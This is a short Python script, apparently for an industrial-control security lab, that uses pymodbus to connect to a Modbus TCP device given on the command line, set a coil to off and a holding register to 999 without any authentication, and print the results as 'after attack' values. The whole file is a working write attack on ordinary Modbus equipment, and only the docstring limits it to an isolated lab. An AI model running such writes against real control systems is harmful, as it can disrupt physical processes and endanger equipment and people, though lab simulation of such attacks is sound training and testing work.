#!/usr/bin/env python3
"""Authorized Modbus write simulation in an isolated SCADA lab."""
import sys
from pymodbus.client import ModbusTcpClient

HOST = sys.argv[1] if len(sys.argv) > 1 else "172.30.0.10"

c = ModbusTcpClient(HOST, port=5020)
if not c.connect():
    print("attack: connection failed")
    sys.exit(1)

try:
    rr1 = c.write_coil(0, False, slave=1)
    rr2 = c.write_register(1, 999, slave=1)

    if rr1.isError() or rr2.isError():
        raise RuntimeError("Modbus write failed")

    coils = c.read_coils(0, 2, slave=1)
    hregs = c.read_holding_registers(0, 2, slave=1)

    print("after attack coils:", coils.bits[:2])
    print("after attack hregs:", hregs.registers[:2])
finally:
    c.close()
